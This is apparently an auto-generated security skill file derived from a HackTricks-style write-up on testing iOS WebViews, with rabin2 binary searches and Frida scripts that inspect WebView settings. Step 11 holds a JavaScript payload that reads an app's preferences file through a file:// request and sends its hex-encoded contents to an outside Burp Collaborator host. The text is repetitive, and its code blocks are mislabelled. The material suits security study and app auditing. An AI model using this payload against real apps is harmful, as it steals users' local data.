---
id: challenge-ios-webviews-cc7a3a
name: iOS WebViews
description: In Objective-C, the JSContext for a UIWebView can be retrieved with the following line of code:
category: web
triggers: [ios webviews, xss, unknown, ios, webviews]
tools: [strings, file, frida]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-bb6aa91ee512
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# iOS WebViews

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-bb6aa91ee512.json` (`TECH-5A6DB0B08C811DFD`)
**Source validation:** `imported`

## When to use

- iOS WebViews
- xss
- Unknown

## Steps

### 1. WebViews types

WebViews are utilized within applications to display web content interactively. Various types of WebViews offer different functionalities and security features for iOS applications. Here's a brief overview: UIWebView, which is no longer recommended from iOS 12 onwards due to its lack of support for disabling JavaScript, making it susceptible to script injection and Cross-Site Scripting (XSS) attacks. WKWebView is the preferred option for incorporating web content into apps, offering enhanced con

```bash
// Example of disabling JavaScript in WKWebView:
WKPreferences *preferences = [[WKPreferences alloc] init];
preferences.javaScriptEnabled = NO;
WKWebViewConfiguration *config = [[WKWebViewConfiguration alloc] init];
config.preferences = preferences;
WKWebView *webView = [[WKWebView alloc] initWithFrame:CGRectZero configuration:config];
```

### 2. **Static Analysis Overview**

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zz ./WheresMyBrowser | egrep "UIWebView$"
```

### 3. **Static Analysis Overview** (command 2)

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zz ./WheresMyBrowser | egrep "WKWebView$"
```

### 4. **Static Analysis Overview** (command 3)

In the process of examining WebViews configurations, two primary types are focused on: UIWebView and WKWebView. For identifying these WebViews within a binary, commands are utilized, searching for specific class references and initialization methods. UIWebView Identification This command helps in locating instances of UIWebView by searching for text strings related to it in the binary. WKWebView Identification Similarly, for WKWebView, this command searches the binary for text strings indicative

```bash
rabin2 -zzq ./WheresMyBrowser | egrep "WKWebView.*frame"
```

### 5. **JavaScript Configuration Verification**

For WKWebView, it's highlighted that disabling JavaScript is a best practice unless required. The compiled binary is searched to confirm that the javaScriptEnabled property is set to false, ensuring that JavaScript is disabled:

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "javascriptenabled"
```

### 6. **Only Secure Content Verification**

WKWebView offers the capability to identify mixed content issues, contrasting with UIWebView. This is checked using the hasOnlySecureContent property to ensure all page resources are loaded through secure connections. The search in the compiled binary is performed as follows:

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "hasonlysecurecontent"
```

### 7. **Dynamic Analysis Insights**

Dynamic analysis involves inspecting the heap for WebView instances and their properties. A script named webviews_inspector.js is used for this purpose, targeting UIWebView, WKWebView, and SFSafariViewController instances. It logs information about found instances, including URLs and settings related to JavaScript and secure content. Heap inspection can be conducted using ObjC.choose() to identify WebView instances and check javaScriptEnabled and hasonlysecurecontent properties. {% code title="w

```bash
ObjC.choose(ObjC.classes['UIWebView'], {
  onMatch: function (ui) {
    console.log('onMatch: ', ui);
    console.log('URL: ', ui.request().toString());
  },
  onComplete: function () {
    console.log('done for UIWebView!');
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('URL: ', wk.URL().toString());
  },
  onComplete: function () {
    console.log('done for WKWebView!');
  }
});

ObjC.choose(ObjC.classes['SFSafariViewController'], {
  onMatch: function (sf) {
    console.log('onMatch: ', sf);
  },
  onComplete: function () {
    console.log('done for SFSafariViewController!');
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('javaScriptEnabled:', wk.configuration().preferences().javaScriptEnabled());
  }
});

ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('hasOnlySecureContent: ', wk.hasOnlySecureContent().toString());
  }
});
```

### 8. **Dynamic Analysis Insights** (command 2)

Dynamic analysis involves inspecting the heap for WebView instances and their properties. A script named webviews_inspector.js is used for this purpose, targeting UIWebView, WKWebView, and SFSafariViewController instances. It logs information about found instances, including URLs and settings related to JavaScript and secure content. Heap inspection can be conducted using ObjC.choose() to identify WebView instances and check javaScriptEnabled and hasonlysecurecontent properties. {% code title="w

```bash
frida -U com.authenticationfailure.WheresMyBrowser -l webviews_inspector.js
```

### 9. WebView Protocol Handling

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```bash
rabin2 -zz ./WheresMyBrowser | grep -i "loadHTMLString"
231 0x0002df6c 24 (4.__TEXT.__objc_methname) ascii loadHTMLString:baseURL:
```

### 10. WebView Protocol Handling (command 2)

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```bash
ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('URL: ', wk.URL().toString());
    console.log('javaScriptEnabled: ', wk.configuration().preferences().javaScriptEnabled());
    console.log('allowFileAccessFromFileURLs: ',
            wk.configuration().preferences().valueForKey_('allowFileAccessFromFileURLs').toString());
    console.log('hasOnlySecureContent: ', wk.hasOnlySecureContent().toString());
    console.log('allowUniversalAccessFromFileURLs: ',
            wk.configuration().valueForKey_('allowUniversalAccessFromFileURLs').toString());
  },
  onComplete: function () {
    console.log('done for WKWebView!');
  }
});
```

### 11. WebView Protocol Handling (command 3)

Handling content in WebViews is a critical aspect, especially when dealing with various protocols such as http(s)://, file://, and tel://. These protocols enable the loading of both remote and local content within apps. It is emphasized that when loading local content, precautions must be taken to prevent users from influencing the file's name or path and from editing the content itself. WebViews offer different methods for content loading. For UIWebView, now deprecated, methods like loadHTMLStr

```bash
String.prototype.hexEncode = function(){
    var hex, i;
    var result = "";
    for (i=0; i<this.length; i++) {
        hex = this.charCodeAt(i).toString(16);
        result += ("000"+hex).slice(-4);
    }
    return result
}

var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
    if (xhr.readyState == XMLHttpRequest.DONE) {
        var xhr2 = new XMLHttpRequest();
        xhr2.open('GET', 'http://187e2gd0zxunzmb5vlowsz4j1a70vp.burpcollaborator.net/'+xhr.responseText.hexEncode(), true);
        xhr2.send(null);
    }
}
xhr.open('GET', 'file:///var/mobile/Containers/Data/Application/ED4E0AD8-F7F7-4078-93CC-C350465048A5/Library/Preferences/com.authenticationfailure.WheresMyBrowser.plist', true);
xhr.send(null);
```

### 12. Accessing `JSContext` in Objective-C

In Objective-C, the JSContext for a UIWebView can be retrieved with the following line of code:

**Expected:** [webView valueForKeyPath:@"documentView.webView.mainFrame.javaScriptContext"]

## Placeholders to review

`DONE`, `GET`, `ED4E0AD8`, `F7F7`, `C350465048A5`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
